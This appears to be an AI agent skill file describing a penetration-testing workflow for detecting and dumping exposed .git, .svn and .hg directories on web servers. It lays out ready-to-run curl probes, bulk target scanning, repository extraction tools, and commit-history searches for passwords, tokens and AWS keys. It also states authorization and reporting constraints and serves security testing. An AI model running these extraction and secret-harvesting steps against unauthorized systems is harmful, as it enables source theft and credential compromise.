---
name: exposed-git-repository
description: >
  .git directory detection, git-dumper for full repo extraction, .git/config analysis,
  extracting source code from exposed repos, GitTools, .svn/.hg exposure.
  Use when testing for exposed version control repositories or extracting source code
  from .git directories.
---

# Exposed Git Repository Discovery and Extraction

## Purpose

Identify and exploit exposed version control system directories (.git, .svn, .hg) on web
servers. Misconfigured deployments frequently leave VCS metadata accessible, enabling full
source code reconstruction, credential harvesting, and commit history analysis. This skill
covers detection, extraction, and post-extraction analysis of exposed repositories.

## Prerequisites

- **git-dumper**: Python tool for downloading exposed .git directories
  - Install: `pip3 install git-dumper`
- **GitTools**: Suite including Finder, Dumper, and Extractor
  - Install: `git clone https://github.com/internetwache/GitTools.git`
- **dvcs-ripper**: Multi-VCS ripper for .git, .svn, .hg, .bzr
  - Install: `git clone https://github.com/kacperszurek/dvcs-ripper.git`
- **Nmap**: For scripted detection of exposed VCS directories
- **curl/wget**: For manual verification of exposed paths
- **svn** and **hg** clients: For SVN and Mercurial extraction
- Authorization to test the target (written scope agreement)

## Core Workflow

### Phase 1 -- Detection

Probe common VCS metadata paths to determine if version control directories are exposed.

1. Check for .git/HEAD (the most reliable indicator):
   ```bash
   curl -s -o /dev/null -w "%{http_code}" https://TARGET/.git/HEAD
   ```
   A 200 response containing `ref: refs/heads/` confirms exposure.

2. Check additional .git paths for corroboration:
   ```bash
   curl -s https://TARGET/.git/config
   curl -s https://TARGET/.git/index
   curl -s https://TARGET/.git/COMMIT_EDITMSG
   curl -s https://TARGET/.git/description
   curl -s https://TARGET/.git/info/refs
   curl -s https://TARGET/.git/packed-refs
   curl -s https://TARGET/.git/logs/HEAD
   ```

3. Check for directory listing on .git/:
   ```bash
   curl -s https://TARGET/.git/
   ```
   If directory listing is enabled, extraction is straightforward.

4. Test for .svn and .hg exposure:
   ```bash
   curl -s -o /dev/null -w "%{http_code}" https://TARGET/.svn/entries
   curl -s -o /dev/null -w "%{http_code}" https://TARGET/.svn/wc.db
   curl -s -o /dev/null -w "%{http_code}" https://TARGET/.hg/store/00manifest.i
   curl -s -o /dev/null -w "%{http_code}" https://TARGET/.hg/dirstate
   curl -s -o /dev/null -w "%{http_code}" https://TARGET/.bzr/branch/last-revision
   ```

5. Use Nmap http-git script for automated detection:
   ```bash
   nmap -p 80,443,8080,8443 --script http-git TARGET
   ```

6. Bulk scan with GitTools Finder across a list of targets:
   ```bash
   ./GitTools/Finder/gitfinder.py -i targets.txt -o results.txt -t 20
   ```

### Phase 2 -- Full Repository Extraction

Once exposure is confirmed, extract the entire repository contents.

1. Extract with git-dumper (preferred method):
   ```bash
   git-dumper https://TARGET/.git/ ./output/TARGET-git
   ```

2. Extract with GitTools Dumper when directory listing is disabled:
   ```bash
   ./GitTools/Dumper/gitdumper.sh https://TARGET/.git/ ./output/TARGET-git
   ```

3. Reconstruct repository objects with GitTools Extractor:
   ```bash
   ./GitTools/Extractor/extractor.sh ./output/TARGET-git ./output/TARGET-extracted
   ```

4. For SVN repositories:
   ```bash
   svn checkout svn://TARGET/ ./output/TARGET-svn
   # Or via HTTP
   dvcs-ripper/rip-svn.pl -v -u https://TARGET/.svn/
   ```

5. For Mercurial repositories:
   ```bash
   dvcs-ripper/rip-hg.pl -v -u https://TARGET/.hg/
   ```

6. Verify extraction integrity:
   ```bash
   cd ./output/TARGET-git
   git fsck
   git log --oneline -20
   ```

### Phase 3 -- Repository Analysis

Examine extracted repository contents for sensitive data and intelligence.

1. Parse .git/config for remote origins, usernames, tokens:
   ```bash
   cat ./output/TARGET-git/.git/config
   ```
   Look for: remote URLs with embedded credentials, user.email, user.name.

2. Review full commit history:
   ```bash
   cd ./output/TARGET-git
   git log --all --oneline --graph
   ```

3. Search for secrets across all commits:
   ```bash
   git log -p --all -S "password" -- .
   git log -p --all -S "api_key" -- .
   git log -p --all -S "secret" -- .
   git log -p --all -S "token" -- .
   git log -p --all -S "AWS_ACCESS" -- .
   ```

4. Use truffleHog for automated secret scanning:
   ```bash
   trufflehog filesystem --directory=./output/TARGET-git --json
   ```

5. Check for configuration files with credentials:
   ```bash
   find ./output/TARGET-git -name "*.env" -o -name "*.config" \
     -o -name "*.yml" -o -name "*.json" -o -name "*.properties" \
     | xargs grep -li -E "(password|secret|key|token)"
   ```

6. Examine deleted files via reflog and dangling objects:
   ```bash
   cd ./output/TARGET-git
   git reflog --all
   git fsck --unreachable --no-reflogs | grep "commit" | cut -d' ' -f3 \
     | xargs -I{} git show {}
   ```

7. List all branches including remote-tracking:
   ```bash
   git branch -a
   git branch -r
   ```

8. Diff between branches for sensitive changes:
   ```bash
   git diff main..develop -- .
   ```

### Phase 4 -- Intelligence Extraction

Derive actionable intelligence from the extracted repository.

1. Identify contributors and their email addresses:
   ```bash
   git log --format='%aN <%aE>' | sort -u
   ```

2. Map the technology stack from source files:
   ```bash
   find . -name "requirements.txt" -o -name "package.json" \
     -o -name "Gemfile" -o -name "pom.xml" -o -name "go.mod" \
     -o -name "Cargo.toml" -o -name "composer.json"
   ```

3. Identify deployment configurations:
   ```bash
   find . -name "Dockerfile" -o -name "docker-compose*" \
     -o -name "*.tf" -o -name "*.tfvars" -o -name "Jenkinsfile" \
     -o -name ".github/workflows/*" -o -name ".gitlab-ci.yml"
   ```

4. Extract database schemas and connection strings:
   ```bash
   find . -name "*.sql" -o -name "migrations" -type d
   grep -rn "jdbc:\|mysql://\|postgres://\|mongodb://" .
   ```

5. Identify internal hostnames and IPs:
   ```bash
   grep -rnoE '([0-9]{1,3}\.){3}[0-9]{1,3}' . | sort -u
   grep -rnoE '[a-zA-Z0-9.-]+\.internal\b' . | sort -u
   ```

## Quick Reference

| Task                        | Command / Tool                                      |
|-----------------------------|-----------------------------------------------------|
| Detect .git exposure        | `curl -s TARGET/.git/HEAD`                          |
| Dump full repo              | `git-dumper URL/.git/ OUTPUT_DIR`                   |
| Dump without dir listing    | `GitTools/Dumper/gitdumper.sh URL/.git/ OUTPUT_DIR` |
| Reconstruct objects         | `GitTools/Extractor/extractor.sh SRC DEST`          |
| Scan secret history         | `trufflehog filesystem --directory=DIR`             |
| Search commits for strings  | `git log -p --all -S "KEYWORD"`                     |
| SVN extraction              | `rip-svn.pl -v -u URL/.svn/`                       |
| Mercurial extraction        | `rip-hg.pl -v -u URL/.hg/`                         |
| Nmap VCS detection          | `nmap --script http-git -p 80,443 TARGET`           |
| List contributors           | `git log --format='%aN <%aE>' \| sort -u`          |

## Constraints

- Obtain explicit written authorization before testing any target.
- Do not modify or push changes to exposed repositories.
- Rate-limit requests during extraction to avoid service disruption.
- Extracted source code may be subject to copyright; handle accordingly.
- Report exposed VCS directories immediately as they represent critical findings.
- Store extracted repositories securely and delete after engagement concludes.
- Some .git directories may be partially exposed (403 on listing but 200 on known paths);
  attempt object-by-object extraction in these cases.
- Large repositories may require significant bandwidth; monitor extraction progress.
- .git/index is a binary format; use `git ls-files --stage` after extraction to enumerate.
